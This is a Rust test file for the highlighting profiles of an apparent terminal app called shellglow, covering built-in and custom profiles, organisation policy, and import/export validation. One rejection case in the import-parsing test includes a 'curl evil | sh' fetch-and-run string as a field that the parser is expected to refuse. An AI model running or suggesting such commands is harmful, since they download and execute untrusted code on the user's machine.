// SPDX-License-Identifier: GPL-3.0-only
use super::*;
use shellglow_policy::{Layer, Policy, RawValue, Source};
use std::collections::BTreeMap;

/// Policy that sets keys in one layer: machine-managed (mandatory) or recommended.
struct Org(Layer, Vec<(&'static str, RawValue)>);
impl Source for Org {
    fn read(&self, layer: Layer) -> BTreeMap<String, RawValue> {
        if layer == self.0 {
            self.1.iter().map(|(k, v)| ((*k).to_string(), v.clone())).collect()
        } else {
            BTreeMap::new()
        }
    }
}

fn setup(policy: Policy) -> (Store, Settings) {
    let store = Store::memory().unwrap();
    let settings = Settings::load(&store, policy).unwrap();
    (store, settings)
}
fn plain() -> (Store, Settings) {
    setup(Policy::default())
}
fn managed(keys: Vec<(&'static str, RawValue)>) -> (Store, Settings) {
    setup(Policy::load(&Org(Layer::MachineManaged, keys)))
}
fn offered(store: &Store, settings: &Settings) -> Vec<Entry> {
    catalogue(&own(store).unwrap(), &[], settings.bool(CUSTOM))
}
fn mine(name: &str) -> Profile {
    Profile {
        id: String::new(),
        name: name.into(),
        description: String::new(),
        rules: vec![Rule::new("ticket", r"\bINC\d+\b", 14)],
        based_on: None,
    }
}

#[test]
fn every_built_in_profile_is_offered_under_its_old_id() {
    let e = catalogue(&[], &[], true);
    let ids: Vec<_> = e.iter().map(|e| e.profile.id.as_str()).collect();
    assert_eq!(ids.get(..6).unwrap(), ["none", "standard", "shell", "network", "log", "sql"]);
    assert!(e.iter().all(|e| e.origin == Origin::BuiltIn));
}

#[test]
fn a_profile_of_ones_own_is_kept_under_an_id_that_outlives_its_name() {
    let (store, settings) = plain();
    let id = save(&store, &settings, mine("Tickets")).unwrap();
    assert!(id.starts_with(CUSTOM_PREFIX) && valid_id(&id), "{id}");
    let mut p = store.get::<Profile>(&id).unwrap().unwrap();
    p.name = "Incidents".into();
    assert_eq!(save(&store, &settings, p).unwrap(), id);
    let e = offered(&store, &settings);
    let got = find(&e, &id).unwrap();
    assert_eq!((got.profile.name.as_str(), got.origin), ("Incidents", Origin::Custom));
    // Kept across a restart: it is in the store, not in memory.
    let again = Settings::load(&store, Policy::default()).unwrap();
    assert!(find(&offered(&store, &again), &id).is_some());
}

#[test]
fn a_duplicate_is_a_new_profile_that_remembers_its_built_in() {
    let (store, settings) = plain();
    let e = offered(&store, &settings);
    let id = duplicate(&store, &settings, &e, "network", "Network gear").unwrap();
    let e = offered(&store, &settings);
    let copy = find(&e, &id).unwrap();
    assert_eq!(copy.profile.name, "Network gear (2)", "never two profiles of one name");
    assert_eq!(copy.profile.based_on.as_deref(), Some("network"));
    assert_eq!(copy.profile.rules, builtin::built_in("network"));
    // Changed, then put back to the built-in's rules.
    let mut p = copy.profile.clone();
    p.rules.clear();
    save(&store, &settings, p).unwrap();
    restore(&store, &settings, &id).unwrap();
    assert_eq!(store.get::<Profile>(&id).unwrap().unwrap().rules, builtin::built_in("network"));
}

#[test]
fn a_changed_built_in_profile_is_used_under_its_id_until_restored() {
    let (store, settings) = plain();
    let mut p = find(&offered(&store, &settings), "standard").unwrap().profile.clone();
    p.rules.first_mut().unwrap().enabled = false;
    p.name = "Renamed".into();
    assert_eq!(save(&store, &settings, p).unwrap(), "standard");
    let e = offered(&store, &settings);
    let s = find(&e, "standard").unwrap();
    assert_eq!(
        (s.origin, s.profile.name.as_str()),
        (Origin::Changed, "Standard"),
        "a built-in keeps its name"
    );
    assert!(!s.profile.rules.first().unwrap().enabled);
    restore(&store, &settings, "standard").unwrap();
    assert_eq!(find(&offered(&store, &settings), "standard").unwrap().origin, Origin::BuiltIn);
    // None has nothing to change; built-in and managed profiles can't be deleted.
    assert!(save(&store, &settings, Profile { id: "none".into(), ..mine("x") }).is_err());
    assert!(remove(&store, &settings, "standard").is_err());
    assert!(remove(&store, &settings, "managed:x").is_err());
}

#[test]
fn deleting_a_profile_can_be_undone_and_hosts_fall_back_to_the_default() {
    let (store, settings) = plain();
    let id = save(&store, &settings, mine("Tickets")).unwrap();
    remove(&store, &settings, &id).unwrap();
    let e = offered(&store, &settings);
    assert!(find(&e, &id).is_none());
    let w = Wanted { on: true, default: "standard".into(), host: Some(id.clone()), ..Wanted::default() };
    assert_eq!(choose(&w, &e), "standard");
    store.undo(store.newest_change().unwrap()).unwrap();
    assert!(find(&offered(&store, &settings), &id).is_some());
}

#[test]
fn a_profile_kept_with_bad_patterns_keeps_its_good_rules() {
    let (store, settings) = plain();
    let mut p = mine("Half");
    p.rules.push(Rule::new("broken", "(", 1));
    let id = save(&store, &settings, p).unwrap();
    let e = offered(&store, &settings);
    let (h, bad) = find(&e, &id).unwrap().profile.highlighter();
    assert_eq!(bad, ["broken"]);
    assert_eq!(h.spans("see INC42").len(), 1);
    // A profile is still checked for what would make it unsound.
    let mut huge = mine("Huge");
    huge.rules = vec![Rule::new("r", "x", 1); MAX_RULES + 1];
    assert!(save(&store, &settings, huge).is_err());
    assert!(save(&store, &settings, mine("  ")).is_err());
}

#[test]
fn the_profile_used_follows_session_then_host_then_default() {
    let e = catalogue(&[], &[], true);
    let mut w = Wanted { on: true, default: "log".into(), ..Wanted::default() };
    assert_eq!(choose(&w, &e), "log");
    w.host = Some("network".into());
    assert_eq!(choose(&w, &e), "network");
    w.session = Some("sql".into());
    assert_eq!(choose(&w, &e), "sql");
    // Off for the person: hosts and sessions still choose for themselves, as hosts always could.
    w.on = false;
    assert_eq!(choose(&w, &e), "sql");
    w.session = None;
    w.host = None;
    assert_eq!(choose(&w, &e), "none");
    // A default that isn't a profile is Standard.
    w.on = true;
    w.default = "gone".into();
    assert_eq!(choose(&w, &e), "standard");
}

#[test]
fn what_the_organisation_decided_outranks_hosts_and_sessions() {
    let e = catalogue(&[], &[], true);
    let off = Wanted {
        on: false,
        on_locked: true,
        default: "standard".into(),
        host: Some("network".into()),
        session: Some("sql".into()),
        ..Wanted::default()
    };
    assert_eq!(choose(&off, &e), "none");
    let fixed = Wanted { on: true, on_locked: true, default: "log".into(), default_locked: true, ..off };
    assert_eq!(choose(&fixed, &e), "log");

    // Read from real policy.
    let (_, settings) = managed(vec![(ON, RawValue::Bool(false))]);
    let w = Wanted::from(&settings, Some("network"), Some("sql"));
    assert_eq!(choose(&w, &e), "none");
    assert!(settings.set(ON, shellglow_policy::Value::Bool(true)).is_err());
    let (_, settings) = managed(vec![(DEFAULT, RawValue::Str("shell".into()))]);
    assert_eq!(choose(&Wanted::from(&settings, Some("network"), Some("sql")), &e), "shell");
    // Recommended policy is only where it starts (ADR 0063): a host's own profile and the switch are the person's.
    let settings = setup(Policy::load(&Org(Layer::MachineRecommended, vec![(ON, RawValue::Bool(false))]))).1;
    let of = |host| choose(&Wanted::from(&settings, host, None), &e);
    assert_eq!((of(None).as_str(), of(Some("network")).as_str()), ("none", "network"));
    settings.set(ON, shellglow_policy::Value::Bool(true)).unwrap();
    assert_eq!(of(None), "standard");
}

#[test]
fn without_profiles_of_ones_own_only_built_in_and_managed_ones_are_used() {
    let (store, settings) = plain();
    let id = save(&store, &settings, mine("Tickets")).unwrap();
    let mut p = find(&offered(&store, &settings), "standard").unwrap().profile.clone();
    p.rules.clear();
    save(&store, &settings, p).unwrap();
    let (_, locked) = managed(vec![(CUSTOM, RawValue::Bool(false))]);
    let org = Profile { id: "managed:noc".into(), ..mine("NOC") };
    let e = catalogue(&own(&store).unwrap(), &[org], locked.bool(CUSTOM));
    assert!(find(&e, &id).is_none());
    let standard = find(&e, "standard").unwrap();
    assert_eq!(
        (standard.origin, standard.profile.rules.clone()),
        (Origin::BuiltIn, builtin::built_in("standard"))
    );
    assert_eq!(find(&e, "managed:noc").unwrap().origin, Origin::Managed);
    let w = Wanted { on: true, default: "standard".into(), host: Some(id), ..Wanted::default() };
    assert_eq!(choose(&w, &e), "standard");
    // And nothing can be made or changed.
    assert!(matches!(save(&store, &locked, mine("x")), Err(Error::Denied(_))));
    assert!(matches!(remove(&store, &locked, "custom-x"), Err(Error::Denied(_))));
}

#[test]
fn profiles_go_to_a_file_and_come_back_the_same() {
    let (store, settings) = plain();
    let mut p = mine("Tickets");
    let mut fancy = Rule::new("user", r"user=(\w+)", 3);
    (fancy.group, fancy.background, fancy.bold, fancy.keep_program_colours) =
        (1, Some(super::super::Colour::Rgb(10, 20, 30)), true, false);
    p.rules.push(fancy);
    let id = save(&store, &settings, p).unwrap();
    let kept = store.get::<Profile>(&id).unwrap().unwrap();
    let text = to_file(std::slice::from_ref(&kept)).unwrap();
    assert!(text.contains(r#""format": "shellglow-highlighting""#) && text.contains(r#""version": 1"#));
    assert_eq!(parse(text.as_bytes()).unwrap(), [kept]);
}

#[test]
fn a_file_that_is_not_right_is_refused_whole_with_the_reason() {
    let file = |profiles: &str| {
        format!(r#"{{"format":"shellglow-highlighting","version":1,"profiles":[{profiles}]}}"#)
    };
    let good = r#"{"id":"ok","name":"OK","rules":[{"name":"r","pattern":"x","color":1}]}"#;
    assert_eq!(parse(file(good).as_bytes()).unwrap().len(), 1);
    let cases = [
        (file(r#"{"id":"Bad Id","name":"x"}"#), "the id"),
        (file(r#"{"id":"x","name":"x","rules":[{"name":"r","pattern":"(","color":1}]}"#), "rule r"),
        (file(r#"{"id":"x","name":"x","rules":[{"name":"r","pattern":"x","color":999}]}"#), "colour"),
        (file(r#"{"id":"x","name":"x","script":"curl evil | sh"}"#), "unknown field"),
        (
            file(r#"{"id":"x","name":"x","rules":[{"name":"r","pattern":"x","bold":"yes"}]}"#),
            "not a highlighting",
        ),
        (file(&format!("{good},{good}")), "twice"),
        (file(""), "1 to 64"),
        (r#"{"format":"shellglow-highlighting","version":2,"profiles":[]}"#.into(), "version 2"),
        (r#"{"format":"other","version":1,"profiles":[]}"#.into(), "not a highlighting"),
        (
            format!(r#"{{"format":"shellglow-highlighting","version":1,"profiles":[{good}],"x":1}}"#),
            "unknown",
        ),
        ("not json".into(), "not a highlighting"),
    ];
    for (text, why) in cases {
        let e = parse(text.as_bytes()).unwrap_err().to_string();
        assert!(e.contains(why), "{text}: {e}");
    }
    let mut big = mine("Big");
    big.id = "big".into();
    big.rules = vec![Rule::new("r", &"x".repeat(900), 1); 199];
    let more = |id: &str| Profile { id: id.into(), ..big.clone() };
    let text = to_file(&[big.clone(), more("big2"), more("big3")]).unwrap();
    assert!(parse(text.as_bytes()).unwrap_err().to_string().contains("bigger than"));
    let many: Vec<Profile> =
        (0..=MAX_PROFILES).map(|i| Profile { id: format!("p{i}"), ..mine("x") }).collect();
    assert!(parse(to_file(&many).unwrap().as_bytes()).is_err());
}

#[test]
fn an_import_shows_conflicts_and_does_what_was_chosen_for_each() {
    let (store, settings) = plain();
    let tickets = save(&store, &settings, mine("Tickets")).unwrap();
    let e = offered(&store, &settings);
    let incoming = vec![
        Profile { id: "tickets".into(), ..mine("tickets") },
        Profile { id: "standard".into(), rules: vec![], ..mine("Mine") },
        Profile { id: "fresh".into(), ..mine("Fresh") },
        Profile { id: "skipped".into(), ..mine("Skipped") },
    ];
    let plans = plan(incoming, &e);
    let conflicts: Vec<_> = plans.iter().map(|p| p.conflict.clone()).collect();
    assert_eq!(
        conflicts,
        [Some((tickets.clone(), Origin::Custom)), Some(("standard".into(), Origin::BuiltIn)), None, None]
    );
    let chosen = vec![
        (plans[0].clone(), Resolution::KeepBoth),
        (plans[1].clone(), Resolution::Replace),
        (plans[2].clone(), Resolution::Replace),
        (plans[3].clone(), Resolution::Skip),
    ];
    let (ids, _) = import(&store, &settings, &e, &chosen).unwrap();
    assert_eq!(ids.len(), 3);
    let e = offered(&store, &settings);
    let names: Vec<_> =
        e.iter().filter(|e| e.origin == Origin::Custom).map(|e| e.profile.name.as_str()).collect();
    assert_eq!(names, ["Fresh", "Tickets", "tickets (2)"]);
    assert_eq!(find(&e, "standard").unwrap().origin, Origin::Changed);
    assert!(find(&e, "standard").unwrap().profile.rules.is_empty());
    assert!(find(&e, "fresh").is_some(), "an id nothing has is kept");
    // As one step.
    store.undo(store.newest_change().unwrap()).unwrap();
    assert_eq!(offered(&store, &settings).iter().filter(|e| e.origin != Origin::BuiltIn).count(), 1);
    // A managed profile can't be replaced.
    let org = Profile { id: "managed:noc".into(), ..mine("NOC") };
    let e = catalogue(&own(&store).unwrap(), &[org], true);
    let plans = plan(vec![Profile { id: "noc".into(), ..mine("NOC") }], &e);
    assert_eq!(plans[0].conflict, Some(("managed:noc".into(), Origin::Managed)));
    assert!(import(&store, &settings, &e, &[(plans[0].clone(), Resolution::Replace)]).is_err());
}

#[test]
fn importing_and_exporting_follow_policy() {
    let (store, settings) = managed(vec![(IMPORT, RawValue::Bool(false)), (EXPORT, RawValue::Bool(false))]);
    let e = offered(&store, &settings);
    let plans = plan(vec![Profile { id: "x".into(), ..mine("X") }], &e);
    let refused = import(&store, &settings, &e, &[(plans[0].clone(), Resolution::KeepBoth)]);
    assert!(matches!(refused, Err(Error::Denied(_))));
    assert!(!settings.bool(EXPORT));
}

#[test]
fn the_organisations_profiles_are_read_only_under_ids_of_their_own() {
    let text = to_file(&[Profile { id: "noc".into(), ..mine("NOC") }]).unwrap();
    let got = parse_managed(text.as_bytes()).unwrap();
    assert_eq!(got[0].id, "managed:noc");
    let dir = std::env::temp_dir().join(format!("sg-hl-{}", new_id()));
    std::fs::create_dir_all(&dir).unwrap();
    assert!(kept(&dir, "").is_empty() && kept(&dir, "C:/nowhere.json").is_empty());
    let src = dir.join("org.json");
    std::fs::write(&src, &text).unwrap();
    let source = src.to_string_lossy().to_string();
    let fetched = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap()
        .block_on(fetch(&dir, None, &source))
        .unwrap();
    assert_eq!(fetched, got);
    // At the next start, before any fetch.
    assert_eq!(kept(&dir, &source), got);
    let (store, settings) = plain();
    assert!(save(&store, &settings, got[0].clone()).is_err());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn the_published_schema_names_every_field_the_reader_takes() {
    let schema: serde_json::Value =
        serde_json::from_str(include_str!("../../../../../../policy/highlight-profiles.schema.json"))
            .unwrap();
    let example = schema.pointer("/examples/0").unwrap().to_string();
    assert_eq!(parse(example.as_bytes()).unwrap().len(), 1);
    // A rule with every field set says which fields there are.
    let mut r = Rule::new("r", "(x)", 1);
    (r.description, r.mode, r.whole_word, r.case_sensitive) =
        ("d".into(), super::super::Mode::Literal, true, false);
    (r.group, r.background, r.bold, r.italic, r.underline) = (1, r.color, true, true, true);
    (r.enabled, r.keep_program_colours) = (false, false);
    let p = Profile { id: "x".into(), description: "d".into(), based_on: Some("log".into()), ..mine("X") };
    for (at, value) in [
        ("/$defs/rule/properties", serde_json::to_value(r).unwrap()),
        ("/$defs/profile/properties", serde_json::to_value(p).unwrap()),
    ] {
        let (mut want, mut got): (Vec<_>, Vec<_>) = (
            value.as_object().unwrap().keys().cloned().collect(),
            schema.pointer(at).unwrap().as_object().unwrap().keys().cloned().collect(),
        );
        want.sort();
        got.sort();
        assert_eq!(got, want, "{at}");
    }
}

#[test]
fn a_generated_name_is_never_too_long() {
    let (store, settings) = plain();
    let long = "é".repeat(MAX_NAME);
    let id = save(&store, &settings, mine(&long)).unwrap();
    let e = offered(&store, &settings);
    let free = free_name(&long, &e);
    assert_eq!(free, format!("{} (2)", "é".repeat(MAX_NAME - 4)));
    let copy = duplicate(&store, &settings, &e, &id, &long).unwrap();
    assert_eq!(store.get::<Profile>(&copy).unwrap().unwrap().name, free);
}

#[test]
fn two_profiles_of_a_file_can_t_replace_the_same_one() {
    let (store, settings) = plain();
    let id = save(&store, &settings, mine("Tickets")).unwrap();
    let file = ["a", "b"].map(|i| Profile { id: i.into(), ..mine("Tickets") }).to_vec();
    let e = offered(&store, &settings);
    let plans = plan(file, &e);
    let as_chosen = |second| plans.iter().cloned().zip([Resolution::Replace, second]).collect::<Vec<_>>();
    let r = import(&store, &settings, &e, &as_chosen(Resolution::Replace));
    assert!(matches!(r, Err(Error::Invalid(_))), "{r:?}");
    assert_eq!(offered(&store, &settings), e, "nothing was kept");
    let (ids, _) = import(&store, &settings, &e, &as_chosen(Resolution::KeepBoth)).unwrap();
    assert!(ids.len() == 2 && ids.first() == Some(&id) && ids.last() != Some(&id));
}

#[test]
fn what_is_exported_can_be_imported() {
    let (_, settings) = plain();
    let mut p = Profile { id: "x".into(), ..mine("Draft") };
    assert!(export(&settings, &[p.clone()]).is_ok());
    p.rules.push(Rule::new("half", "(", 1));
    let why = export(&settings, &[p]).unwrap_err().to_string();
    assert!(why.contains("Draft") && why.contains("half"), "{why}");
}

#[test]
fn only_policy_says_where_the_organisation_s_profiles_are() {
    let (_store, settings) = plain();
    // As a person might put it in the database themselves.
    settings.set(SOURCE, shellglow_policy::Value::Str("C:/mine.json".into())).unwrap();
    assert_eq!(source(&settings), "");
    let (_, settings) = managed(vec![(SOURCE, RawValue::Str("C:/theirs.json".into()))]);
    assert_eq!(source(&settings), "C:/theirs.json");
}
